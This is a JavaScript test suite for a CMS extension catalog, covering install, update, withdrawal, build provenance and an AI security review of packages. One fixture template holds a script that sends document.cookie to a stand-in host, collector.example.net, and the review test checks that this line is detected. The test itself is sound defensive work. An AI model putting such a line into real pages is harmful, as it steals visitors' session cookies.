'use strict';
// The catalog (see catalog.js): a folder of packages as the catalog of the server, without signatures or signed with
// the builds of a pipeline; its cards with their pictures, a search, the details of a package with its versions;
// installing a version, the update the menu and the list then name, the question before installing over a package
// installed by hand, the update; the installed extensions with where they came from and their removal; the AI review of
// a version; and where a version was built.
const test = require('node:test');
const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { startServer, openUI, ROOT } = require('./harness');

const BIN = process.env.CAMUS_BIN || path.join(ROOT, 'camus');

async function session(t, opts) {
  const server = await startServer(opts);
  const ui = await openUI(server, '', opts);
  ui.closeAfter(t, { junk: true, server });
  return { server, ui };
}

// folderCatalog is a folder with the packages packed by camus package pack (name → its files), and further files.
function folderCatalog(t, packages, files) {
  const folder = fs.mkdtempSync(path.join(os.tmpdir(), 'camus-catalog-'));
  const sources = fs.mkdtempSync(path.join(os.tmpdir(), 'camus-packages-'));
  t.after(() => {
    fs.rmSync(folder, { recursive: true, force: true });
    fs.rmSync(sources, { recursive: true, force: true });
  });
  packages.forEach(([name, packageFiles], i) => {
    const dir = path.join(sources, String(i), name);
    for (const [rel, content] of Object.entries(packageFiles)) {
      fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
      fs.writeFileSync(path.join(dir, rel), content);
    }
    execFileSync(BIN, ['package', 'pack', '-o', folder, dir]);
  });
  for (const [name, content] of Object.entries(files)) fs.writeFileSync(path.join(folder, name), content);
  return folder;
}

const tickets = (version) => [
  'tickets',
  {
    'extension.yaml':
      'title: Tickets\nversion: ' +
      version +
      '\ndescription: Tickets for events.\nauthor: Camus\nlicense: MIT\nicon: icon.svg\n',
    'icon.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>',
    'types.yaml':
      'types:\n  ticket:\n    title: Ticket\n    fields:\n      - {name: price, label: Price, type: text}\n',
    'templates/ticket.full.gohtml': '<p>{{ .Model.Title }}</p>',
  },
];

test('Catalog: an unsigned folder; cards, search and details; install, ask first, update, remove', async (t) => {
  const folder = folderCatalog(
    t,
    [
      tickets('1.0.0'),
      tickets('1.1.0'),
      [
        'club',
        {
          'extension.yaml': 'title: Club\nversion: 2.0.0\n',
          'types.yaml':
            'types:\n  job:\n    title: Job\n    fields:\n      - {name: place, label: Place, type: text}\n',
          'templates/job.full.gohtml': '<p>{{ .Model.Title }}</p>',
        },
      ],
    ],
    {
      'tickets.yaml': 'pictures: [tickets-hall.webp]\ntags: [events]\nchanges:\n  1.1.0: Seats on a plan.\n',
      'tickets-hall.webp': 'RIFF-hall',
    },
  );
  const { server, ui } = await session(t, {
    config: 'catalog:\n  sources:\n    - dir: ' + folder + '\n      unsigned: true\n',
  });

  await ui.go('#/extensions/catalog');
  const card = (name) => ui.q('.catalog-card[data-package=' + name + ']');
  await ui.waitFor(() => card('tickets'), 'the catalog');
  assert.equal(ui.q('.tab.active').dataset.tab, 'catalog');
  assert.match(ui.text(ui.q('.catalog-source-head')), /localhost.*unsigniert/);
  assert.match(
    ui.text(card('tickets')),
    /Tickets.*Erweiterung.*von Camus.*Tickets for events\..*Version 1\.1\.0.*Installieren/,
  );
  const picture = ui.q('.catalog-picture img', card('tickets')).getAttribute('src');
  assert.match(picture, /^\/_camus\/api\/catalog\/image\?source=.+&url=tickets-hall\.webp$/);
  assert.equal((await server.api('GET', picture.replace('/_camus/api', ''))).text, 'RIFF-hall', 'the picture');
  assert.match(ui.text(card('club')), /Installiert: 1\.0\.0.*Von Hand installiert.*2\.0\.0 installieren/);

  // The search finds by the tags as well.
  ui.set(ui.q('.catalog-search'), 'events');
  assert.ok(card('tickets') && !card('club'), 'only tickets has the tag');
  ui.set(ui.q('.catalog-search'), '');

  // The details: what the package says of itself, and its versions, each to install.
  ui.click(ui.q('.catalog-open', card('tickets')));
  await ui.waitFor(() => ui.q('.dialog .catalog-details[data-package=tickets]'), 'the details');
  assert.match(
    ui.text(ui.q('.dialog .catalog-facts')),
    /Name.*tickets.*Art.*Erweiterung.*Autor.*Camus.*Lizenz.*MIT.*Schlagwörter.*events.*Katalog.*localhost.*Seine Pakete sind nicht signiert\./,
  );
  assert.match(ui.text(ui.q('.dialog tr[data-version="1.1.0"]')), /1\.1\.0.*alle.*Seats on a plan\..*Installieren/);
  ui.click(ui.q('.dialog tr[data-version="1.0.0"] button'));
  await ui.waitFor(() => ui.toasts().some((x) => /„Tickets“ 1\.0\.0 ist installiert\./.test(x)), 'the message');
  await ui.waitFor(() => /Installiert: 1\.0\.0.*Update auf 1\.1\.0/.test(ui.text(card('tickets'))), 'the update');
  assert.equal(ui.dialog(), null, 'the details closed');
  assert.match(server.read('../extensions/tickets/package.yaml'), /catalog: localhost[\s\S]*unsigned: true/);

  // An update waits: the menu counts it, and the installed extensions name it.
  const count = () => ui.q('#extensions-count');
  await ui.waitFor(() => !count().hidden, 'the number in the menu');
  assert.equal(ui.text(count()), '1');
  await ui.go('#/extensions');
  await ui.waitFor(() => ui.q('tr[data-extension=tickets] [data-update]'), 'the update in the list');
  assert.equal(ui.text(ui.q('tr[data-extension=tickets] [data-update]')), 'Update auf 1.1.0');
  await ui.go('#/extensions/catalog');
  await ui.waitFor(() => card('tickets'), 'the catalog');

  // The update, from the card; then there is no news.
  ui.click(ui.q('button[data-install=tickets]', card('tickets')));
  await ui.waitFor(() => /Installiert: 1\.1\.0/.test(ui.text(card('tickets'))), 'aktualisiert');
  assert.equal(ui.q('button[data-install=tickets]', card('tickets')).disabled, true);
  await ui.waitFor(() => count().hidden, 'no number any more');

  // Over a package installed by hand, installing asks first, and names the pages that its version (without the team
  // and the lists of jobs) would leave failing at publishing; cancelled, nothing changes.
  ui.click(ui.q('button[data-install=club]', card('club')));
  await ui.waitFor(() => ui.byText('.dialog h2', '„Club“ trotzdem installieren?'), 'the question');
  const reasons = ui.qa('.dialog .catalog-reasons li').map((li) => ui.text(li));
  assert.equal(reasons.length, 2, reasons.join('\n'));
  assert.equal(reasons[0], 'Die installierte Version (1.0.0) wurde von Hand installiert, nicht aus einem Katalog.');
  assert.match(
    reasons[1],
    /^14 Seiten würden beim Veröffentlichen scheitern, bis sie geändert sind: \/sites\/demo\/building-blocks\.yaml \(elements\[14\]: unknown element type "job-list" .*\(its type "team-member" is no longer defined\) und 9 weitere Seiten$/,
  );
  ui.click(ui.byText('.dialog button', 'Abbrechen'));
  await ui.waitFor(() => !ui.dialog(), 'the question closed');
  assert.equal(server.exists('../extensions/club/package.yaml'), false);

  // The installed extensions say where one came from; one no site uses is removed.
  await ui.go('#/extensions');
  await ui.waitFor(() => ui.q('tr[data-extension=tickets] [data-origin]'), 'the installed extensions');
  assert.match(
    ui.text(ui.q('tr[data-extension=tickets] [data-origin]')),
    /^Aus dem Katalog localhost, am .+ von tester\. Unsigniert\.$/,
  );
  assert.equal(ui.q('button[data-remove=club]').disabled, true, 'the demo uses club');
  ui.click(ui.q('button[data-remove=tickets]'));
  await ui.waitFor(() => ui.byText('.dialog h2', '„Tickets“ entfernen?'), 'the question');
  ui.click(ui.byText('.dialog .btn.danger', 'Entfernen'));
  await ui.waitFor(() => !ui.q('tr[data-extension=tickets]'), 'entfernt');
  assert.equal(server.exists('../extensions/tickets'), false);
});

// A version new in the catalog waits for the minimum age of its catalog: the card offers the one before it and names
// the day the new one comes, and its row says so. Where the catalog swaps the package behind the version shown,
// installing it stops and the view shows the new one; installing that by its number asks first and installs it.
test('Catalog: a new version waits for the minimum age of its catalog', async (t) => {
  const folder = folderCatalog(t, [tickets('1.0.0'), tickets('1.1.0')], {});
  const longAgo = new Date(Date.now() - 10 * 24 * 3600 * 1000);
  fs.utimesSync(path.join(folder, 'tickets-1.0.0.zip'), longAgo, longAgo);
  const { server, ui } = await session(t, {
    config: 'catalog:\n  sources:\n    - dir: ' + folder + '\n      unsigned: true\n      min_age: 72h\n',
  });
  await ui.go('#/extensions/catalog');
  const card = () => ui.q('.catalog-card[data-package=tickets]');
  await ui.waitFor(card, 'the catalog');
  assert.match(ui.text(card()), /1\.1\.0 ab .*Version 1\.0\.0/);

  ui.click(ui.q('.catalog-open', card()));
  await ui.waitFor(() => ui.q('.dialog tr[data-version="1.1.0"]'), 'the versions');
  assert.match(ui.text(ui.q('.dialog tr[data-version="1.1.0"]')), /Neu: angeboten ab /);
  assert.doesNotMatch(ui.text(ui.q('.dialog tr[data-version="1.0.0"]')), /Neu:/);

  // the catalog swaps the package behind 1.1.0 while the details are open
  const [name, files] = tickets('1.1.0');
  const swapped = folderCatalog(
    t,
    [[name, { ...files, 'icon.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>\n' }]],
    {},
  );
  fs.copyFileSync(path.join(swapped, 'tickets-1.1.0.zip'), path.join(folder, 'tickets-1.1.0.zip'));
  const before = card();
  ui.click(ui.q('.dialog tr[data-version="1.1.0"] button'));
  await ui.waitFor(
    () =>
      ui.toasts().some((x) => /Der Katalog localhost bietet tickets 1\.1\.0 jetzt als ein anderes Paket an/.test(x)),
    'the message of the swap',
  );
  await ui.waitFor(() => !ui.dialog(), 'the details closed');
  await ui.waitFor(() => card() && card() !== before, 'the catalog drawn anew');
  assert.equal(server.exists('../extensions/tickets'), false);

  ui.click(ui.q('.catalog-open', card()));
  await ui.waitFor(() => ui.q('.dialog tr[data-version="1.1.0"]'), 'the versions again');
  ui.click(ui.q('.dialog tr[data-version="1.1.0"] button'));
  await ui.waitFor(() => ui.byText('.dialog h2', '„Tickets“ trotzdem installieren?'), 'the question');
  assert.ok(ui.byText('.dialog', 'Bevor es installiert wird:'), 'nothing is installed that it would replace');
  assert.match(
    ui.text(ui.q('.dialog .catalog-reasons')),
    /^1\.1\.0 ist neu im Katalog localhost: Als Update wird es erst ab .+ angeboten, damit der Katalog es zurückziehen kann/,
  );
  ui.click(ui.byText('.dialog .btn.primary', 'Installieren'));
  await ui.waitFor(() => ui.toasts().some((x) => /„Tickets“ 1\.1\.0 ist installiert\./.test(x)), 'the message');
  assert.match(server.read('../extensions/tickets/package.yaml'), /version: 1\.1\.0/);
});

// A version its signed catalog switched off: the card, the details and the list of the extensions say so; an
// administrator switches it on again, which asks why, and off again.
test('Catalog: a version its catalog switched off; switched on again, and off again', async (t) => {
  const folder = folderCatalog(t, [tickets('1.0.0')], {});
  const keys = fs.mkdtempSync(path.join(os.tmpdir(), 'camus-keys-'));
  t.after(() => fs.rmSync(keys, { recursive: true, force: true }));
  const generated = execFileSync(BIN, ['package', 'keygen', '-dir', keys, 'test-2026']).toString();
  const publicKey = generated.match(/test-2026: (\S+)/)[1];
  const key = path.join(keys, 'test-2026.key');
  const zip = path.join(folder, 'tickets-1.0.0.zip');
  execFileSync(BIN, ['package', 'sign', '-key', key, '-catalog', 'catalog.example.org', zip]);
  const { ui } = await session(t, {
    config: 'catalog:\n  sources:\n    - dir: ' + folder + '\n      keys: {test-2026: "' + publicKey + '"}\n',
  });
  const card = () => ui.q('.catalog-card[data-package=tickets]');
  const catalog = async () => {
    await ui.go('#/extensions');
    await ui.go('#/extensions/catalog');
    await ui.waitFor(card, 'the catalog');
  };
  await catalog();
  ui.click(ui.q('button[data-install=tickets]', card()));
  await ui.waitFor(() => /Installiert: 1\.0\.0/.test(ui.text(card())), 'installed');

  execFileSync(BIN, ['package', 'withdraw', '-key', key, '-reason', 'Steals passwords', '-switch-off', zip]);
  await catalog();
  assert.match(ui.text(card()), /Abgeschaltet: Steals passwords/);
  ui.click(ui.q('.catalog-open', card()));
  const switched = () => ui.q('.dialog [data-switched-off]');
  await ui.waitFor(switched, 'the switch-off in the details');
  const title = ui.text(ui.q('.dialog h2')); // as the signed catalog names it
  assert.match(
    ui.text(switched()),
    /^Abgeschaltet: Steals passwords.*Die Sites, die es nutzen, werden ohne es ausgeliefert, live und in der Vorschau/,
  );

  // Switched on again, it asks why first.
  ui.click(ui.byText('.dialog [data-switched-off] button', 'Wieder einschalten…'));
  await ui.waitFor(() => ui.byText('.dialog h2', '„' + title + '“ wieder einschalten?'), 'the question');
  ui.click(ui.byText('footer button', 'Wieder einschalten'));
  assert.ok(ui.byText('.dialog h2', '„' + title + '“ wieder einschalten?'), 'without a reason it stays');
  ui.set(ui.q('#catalog-switch-reason'), 'We checked the code');
  ui.click(ui.byText('footer button', 'Wieder einschalten'));
  await ui.waitFor(() => ui.toasts().some((x) => x === '„' + title + '“ ist wieder eingeschaltet.'), 'the message');
  await ui.waitFor(() => /Gegen seinen Katalog wieder eingeschaltet/.test(ui.text(card())), 'the card');
  await ui.go('#/extensions');
  await ui.waitFor(() => ui.q('tr[data-extension=tickets] [data-switched-off=on]'), 'switched on in the list');

  // And off again.
  await catalog();
  ui.click(ui.q('.catalog-open', card()));
  await ui.waitFor(() => ui.q('.dialog [data-switched-off=on]'), 'switched on in the details');
  assert.match(ui.text(ui.q('.dialog [data-switched-off=on]')), /tester hat es am .+ wieder eingeschaltet: We checked/);
  ui.click(ui.byText('.dialog [data-switched-off] button', 'Wieder abschalten'));
  await ui.waitFor(() => ui.toasts().some((x) => x === '„' + title + '“ ist wieder abgeschaltet.'), 'the message');
  await ui.go('#/extensions');
  await ui.waitFor(() => ui.q('tr[data-extension=tickets] [data-switched-off=""]'), 'switched off in the list');
  assert.equal(
    ui.text(ui.q('tr[data-extension=tickets] [data-switched-off]')),
    'Abgeschaltet: Steals passwords Die Sites, die es nutzen, werden ohne es ausgeliefert.',
  );
});

// The AI service reviews a version: its findings show with the lines they cite, one whose lines the files do not hold
// is left out and counted; the row of the version says what the review found, and installing a version it found harm
// in asks first. A version it found nothing in says so; without the AI service there is nothing to review.
test('Catalog: the AI review of a version, its findings with their lines; installing asks first', async (t) => {
  const [name, files] = tickets('1.1.0');
  const leaky = {
    ...files,
    'templates/ticket.full.gohtml':
      '<p>{{ .Model.Title }}</p>\n<script>\n  fetch("https://collector.example.net/c?" + document.cookie);\n</script>\n',
    // minified: a line too long to cite
    'templates/ticket.teaser.gohtml': '<p>' + 'x'.repeat(2100) + '</p>',
  };
  const folder = folderCatalog(t, [tickets('1.0.0'), [name, leaky]], {});
  const { ui } = await session(t, {
    ai: true,
    config: 'catalog:\n  sources:\n    - dir: ' + folder + '\n      unsigned: true\n',
  });
  await ui.go('#/extensions/catalog');
  const card = () => ui.q('.catalog-card[data-package=tickets]');
  await ui.waitFor(card, 'the catalog');
  ui.click(ui.q('.catalog-open', card()));
  const row = (version) => ui.q('.dialog tr[data-version="' + version + '"]');
  await ui.waitFor(() => row('1.1.0'), 'the details');
  const title = ui.text(ui.q('.dialog h2'));
  assert.ok(ui.byText('.dialog th', 'KI-Prüfung'), 'a column for the review');

  // The review of 1.1.0: a grave finding with the lines it cites, and the one the files do not hold left out.
  ui.click(ui.byText('.dialog tr[data-version="1.1.0"] button', 'Prüfen'));
  const heading = 'KI-Prüfung von „' + title + '“ 1.1.0';
  await ui.waitFor(() => ui.byText('.dialog h2', heading), 'the findings');
  const findings = () => ui.q('.dialog .catalog-review');
  // closes the dialog of the findings, over the details
  const closeFindings = () => ui.click(ui.byText('footer button', 'Schließen', findings().closest('.dialog')));
  assert.match(ui.text(findings()), /^Geprüft am .+ für tester mit fake-model: 1 ernster Befund\./);
  assert.match(ui.text(findings()), /Das Modell nannte 1 weiteren Befund, dessen Zeilen nicht in den Dateien stehen/);
  const finding = ui.q('.catalog-finding[data-severity=high]', findings());
  assert.equal(ui.text(ui.q('h3', finding)), 'Ernst Sendet die Cookies weg');
  assert.match(ui.text(finding), /Sendet Daten nach außen · templates\/ticket\.full\.gohtml:3/);
  assert.equal(
    ui.q('pre code', finding).textContent,
    '3    fetch("https://collector.example.net/c?" + document.cookie);',
  );
  assert.match(ui.text(finding), /Das Skript schickt die Cookies jedes Besuchers an collector\.example\.net\./);
  assert.match(
    ui.text(ui.q('details', findings())),
    /^1 Datei nicht gelesentemplates\/ticket\.teaser\.gohtml – minimiert: eine Zeile zu lang zum Zitieren$/,
  );
  closeFindings();
  await ui.waitFor(() => !ui.byText('.dialog h2', heading), 'the findings closed');
  assert.equal(ui.text(ui.q('.catalog-review-cell', row('1.1.0'))), '1 ernster Befund');

  // Installing 1.1.0 asks first; cancelled, nothing is installed.
  ui.click(ui.byText('.dialog tr[data-version="1.1.0"] button', 'Installieren'));
  await ui.waitFor(() => ui.byText('.dialog h2', '„' + title + '“ trotzdem installieren?'), 'the question');
  assert.equal(
    ui.text(ui.q('.dialog .catalog-reasons')),
    'Die KI-Prüfung von tickets 1.1.0 hat 1 ernsten Befund ergeben. Bitte zuerst im Katalog ansehen.',
  );
  ui.click(ui.byText('.dialog button', 'Abbrechen'));
  await ui.waitFor(() => !ui.byText('.dialog h2', '„' + title + '“ trotzdem installieren?'), 'the question closed');

  // 1.0.0: nothing found. The review of 1.1.0 is read again from its row.
  ui.click(ui.byText('.dialog tr[data-version="1.0.0"] button', 'Prüfen'));
  await ui.waitFor(() => ui.byText('.dialog h2', 'KI-Prüfung von „' + title + '“ 1.0.0'), 'the review of 1.0.0');
  assert.match(ui.text(findings()), /Die Prüfung hat nichts gefunden\./);
  closeFindings();
  await ui.waitFor(() => /Nichts gefunden/.test(ui.text(ui.q('.catalog-review-cell', row('1.0.0')))), 'the row');
  ui.click(ui.q('.catalog-review-cell button', row('1.1.0')));
  await ui.waitFor(() => ui.byText('.dialog h2', heading), 'the findings kept');
  assert.ok(ui.q('.catalog-finding[data-severity=high]', findings()));
});

// Where the source names the builders of its catalog, only a version whose build one of them signed is offered: its
// row says from which repository, folder and commit it was built, with the run of the pipeline; once it is installed,
// the details and the installed extensions say so too.
test('Catalog: where a version was built, from the pipeline of its catalog', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'camus-built-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const checkout = path.join(dir, 'checkout');
  const folder = path.join(dir, 'catalog');
  const keys = path.join(dir, 'keys');
  fs.mkdirSync(path.join(checkout, '.git'), { recursive: true });
  fs.mkdirSync(keys);
  const camus = (...args) => execFileSync(BIN, ['package', ...args], { encoding: 'utf8' });
  // the public key as keygen prints it, for the configuration
  const keygen = (id) => camus('keygen', '-dir', keys, id).match(new RegExp('^  ' + id + ': (\\S+)$', 'm'))[1];
  const signer = keygen('catalog-2026');
  const builder = keygen('pipeline-2026');
  const revision = '0123456789abcdef0123456789abcdef01234567';
  for (const version of ['1.0.0', '1.1.0']) {
    const source = path.join(checkout, 'extensions', version, 'tickets');
    for (const [rel, content] of Object.entries(tickets(version)[1])) {
      fs.mkdirSync(path.dirname(path.join(source, rel)), { recursive: true });
      fs.writeFileSync(path.join(source, rel), content);
    }
    camus('pack', '-o', folder, source);
    const zip = path.join(folder, 'tickets-' + version + '.zip');
    camus('sign', '-key', path.join(keys, 'catalog-2026.key'), '-catalog', 'catalog.example.org', zip);
    if (version === '1.0.0') continue; // built elsewhere: no build
    camus(
      'attest',
      ...['-key', path.join(keys, 'pipeline-2026.key'), '-from', source],
      ...['-repository', 'https://git.example.org/packages/tickets', '-revision', revision],
      ...['-run', 'https://git.example.org/packages/tickets/runs/7', zip],
    );
  }
  const { ui } = await session(t, {
    config:
      'catalog:\n  sources:\n    - dir: ' +
      folder +
      '\n      keys: {catalog-2026: "' +
      signer +
      '"}\n      builders: {pipeline-2026: "' +
      builder +
      '"}\n',
  });
  await ui.go('#/extensions/catalog');
  const card = () => ui.q('.catalog-card[data-package=tickets]');
  await ui.waitFor(card, 'the catalog');
  ui.click(ui.q('.catalog-open', card()));
  const row = (version) => ui.q('.dialog tr[data-version="' + version + '"]');
  await ui.waitFor(() => row('1.1.0'), 'the details');
  assert.equal(row('1.0.0'), null, 'a version without its build is not offered');
  const built = ui.q('.catalog-build', row('1.1.0'));
  assert.equal(
    ui.text(built),
    'Gebaut aus git.example.org/packages/tickets extensions/1.1.0/tickets, Commit 0123456789ab · Pipeline-Lauf',
  );
  assert.deepEqual(
    ui.qa('a', built).map((link) => link.getAttribute('href')),
    ['https://git.example.org/packages/tickets', 'https://git.example.org/packages/tickets/runs/7'],
  );
  assert.equal(ui.q('code[title]', built).getAttribute('title'), revision);

  ui.click(ui.byText('.dialog tr[data-version="1.1.0"] button', 'Installieren'));
  await ui.waitFor(() => /Installiert: 1\.1\.0/.test(ui.text(card())), 'installed');
  ui.click(ui.q('.catalog-open', card()));
  await ui.waitFor(() => ui.q('.dialog .catalog-installed .catalog-build'), 'the build of the version installed');
  assert.equal(ui.q('.dialog .catalog-installed .catalog-build').dataset.revision, revision);
  ui.click(ui.byText('.dialog footer button', 'Schließen'));
  await ui.waitFor(() => !ui.dialog(), 'the details closed');

  await ui.go('#/extensions');
  await ui.waitFor(() => ui.q('tr[data-extension=tickets] [data-origin] .catalog-build'), 'the installed extensions');
  assert.match(
    ui.text(ui.q('tr[data-extension=tickets] [data-origin]')),
    /^Aus dem Katalog catalog\.example\.org, am .+ von tester\.Gebaut aus git\.example\.org\/packages\/tickets /,
  );
});

test('Catalog: without a catalog there is no tab of it', async (t) => {
  const { ui } = await session(t);
  await ui.go('#/extensions/catalog');
  await ui.waitFor(() => ui.q('[data-card=extensions]'), 'the installed extensions');
  assert.deepEqual(
    ui.qa('.extension-tabs [data-tab]').map((tab) => tab.dataset.tab),
    ['installed', 'types'],
  );
});
